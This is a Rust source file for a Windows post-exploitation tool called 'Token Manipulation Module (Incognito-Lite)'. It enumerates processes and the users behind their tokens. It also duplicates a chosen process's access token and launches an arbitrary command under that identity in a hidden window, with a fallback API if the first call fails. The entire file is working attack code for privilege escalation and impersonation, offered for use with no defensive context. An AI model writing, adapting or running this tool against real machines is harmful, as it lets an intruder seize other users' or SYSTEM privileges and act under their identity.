use std::env;
use std::ptr::{null, null_mut};
use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::Security::*;
use windows_sys::Win32::System::Threading::*;
use windows_sys::Win32::System::Diagnostics::ToolHelp::*;

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 2 {
        print_usage();
        return;
    }

    match args[1].as_str() {
        "list" => list_tokens(),
        "impersonate" => {
            if args.len() < 4 {
                println!("[!] Usage: token impersonate <pid> <command>");
                return;
            }
            let pid: u32 = args[2].parse().unwrap_or(0);
            let cmd = args[3..].join(" ");
            impersonate_pid(pid, &cmd);
        }
        _ => print_usage(),
    }
}

fn print_usage() {
    println!("Token Manipulation Module (Incognito-Lite)");
    println!("Usage:");
    println!("  token list                          - List processes and token owners");
    println!("  token impersonate <pid> <command>   - Run command as another process token");
}

fn list_tokens() {
    println!("{:<8} {:<20} {:<30}", "PID", "Process", "User Token");
    println!("{}", "-".repeat(60));

    unsafe {
        let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snapshot == INVALID_HANDLE_VALUE {
            return;
        }

        let mut entry: PROCESSENTRY32W = std::mem::zeroed();
        entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;

        if Process32FirstW(snapshot, &mut entry) != 0 {
            loop {
                let pid = entry.th32ProcessID;
                let name = String::from_utf16_lossy(&entry.szExeFile)
                    .trim_matches(char::from(0))
                    .to_string();

                let user = get_process_user(pid);
                println!("{:<8} {:<20} {:<30}", pid, name, user);

                if Process32NextW(snapshot, &mut entry) == 0 {
                    break;
                }
            }
        }
        CloseHandle(snapshot);
    }
}

fn get_process_user(pid: u32) -> String {
    unsafe {
        let h_proc = OpenProcess(PROCESS_QUERY_INFORMATION, 0, pid);
        if h_proc == 0 {
            return "Access Denied".to_string();
        }

        let mut h_token: HANDLE = 0;
        if OpenProcessToken(h_proc, TOKEN_QUERY, &mut h_token) == 0 {
            CloseHandle(h_proc);
            return "N/A".to_string();
        }

        let mut size: u32 = 0;
        GetTokenInformation(h_token, TokenUser, null_mut(), 0, &mut size);

        let mut buffer = vec![0u8; size as usize];
        if GetTokenInformation(h_token, TokenUser, buffer.as_mut_ptr() as *mut _, size, &mut size) == 0 {
            CloseHandle(h_token);
            CloseHandle(h_proc);
            return "Error".to_string();
        }

        let token_user = buffer.as_ptr() as *const TOKEN_USER;
        let sid = (*token_user).User.Sid;

        let mut name_len: u32 = 256;
        let mut dom_len: u32 = 256;
        let mut name = vec![0u16; 256];
        let mut dom = vec![0u16; 256];
        let mut use_type: i32 = 0;

        if LookupAccountSidW(
            null(),
            sid,
            name.as_mut_ptr(),
            &mut name_len,
            dom.as_mut_ptr(),
            &mut dom_len,
            &mut use_type,
        ) != 0
        {
            let user_name = String::from_utf16_lossy(&name[..name_len as usize]);
            let domain = String::from_utf16_lossy(&dom[..dom_len as usize]);
            CloseHandle(h_token);
            CloseHandle(h_proc);
            return format!("{}\\{}", domain, user_name);
        }

        CloseHandle(h_token);
        CloseHandle(h_proc);
        "Unknown".to_string()
    }
}

fn impersonate_pid(pid: u32, cmd_line: &str) {
    println!("[*] Attempting to impersonate PID: {}", pid);

    unsafe {
        let h_proc = OpenProcess(PROCESS_QUERY_INFORMATION, 0, pid);
        if h_proc == 0 {
            println!("[!] Failed to open process: {}", pid);
            return;
        }

        let mut h_token: HANDLE = 0;
        if OpenProcessToken(h_proc, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_ASSIGN_PRIMARY, &mut h_token) == 0 {
            println!("[!] Failed to open process token.");
            CloseHandle(h_proc);
            return;
        }

        let mut h_dup_token: HANDLE = 0;
        if DuplicateTokenEx(
            h_token,
            0x02000000, // MAXIMUM_ALLOWED
            null(),
            SecurityImpersonation,
            TokenPrimary,
            &mut h_dup_token,
        ) == 0
        {
            println!("[!] Failed to duplicate token.");
            CloseHandle(h_token);
            CloseHandle(h_proc);
            return;
        }

        let mut si: STARTUPINFOW = std::mem::zeroed();
        si.cb = std::mem::size_of::<STARTUPINFOW>() as u32;
        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();

        let mut cmd_utf16: Vec<u16> = cmd_line.encode_utf16().chain(Some(0)).collect();

        if CreateProcessAsUserW(
            h_dup_token,
            null(),
            cmd_utf16.as_mut_ptr(),
            null(),
            null(),
            0,
            CREATE_NO_WINDOW,
            null(),
            null(),
            &si,
            &mut pi,
        ) != 0
        {
            println!("[+] Process created successfully! PID: {}", pi.dwProcessId);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        } else {
            let err = GetLastError();
            println!("[!] CreateProcessAsUserW failed with error: {}", err);
            
            // Try CreateProcessWithTokenW as fallback (requires SeImpersonate)
            if CreateProcessWithTokenW(
                h_dup_token,
                LOGON_WITH_PROFILE,
                null(),
                cmd_utf16.as_mut_ptr(),
                CREATE_NO_WINDOW,
                null(),
                null(),
                &si,
                &mut pi,
            ) != 0 {
                println!("[+] Process created via CreateProcessWithTokenW! PID: {}", pi.dwProcessId);
                CloseHandle(pi.hProcess);
                CloseHandle(pi.hThread);
            } else {
                println!("[!] CreateProcessWithTokenW also failed. Error: {}", GetLastError());
            }
        }

        CloseHandle(h_dup_token);
        CloseHandle(h_token);
        CloseHandle(h_proc);
    }
}
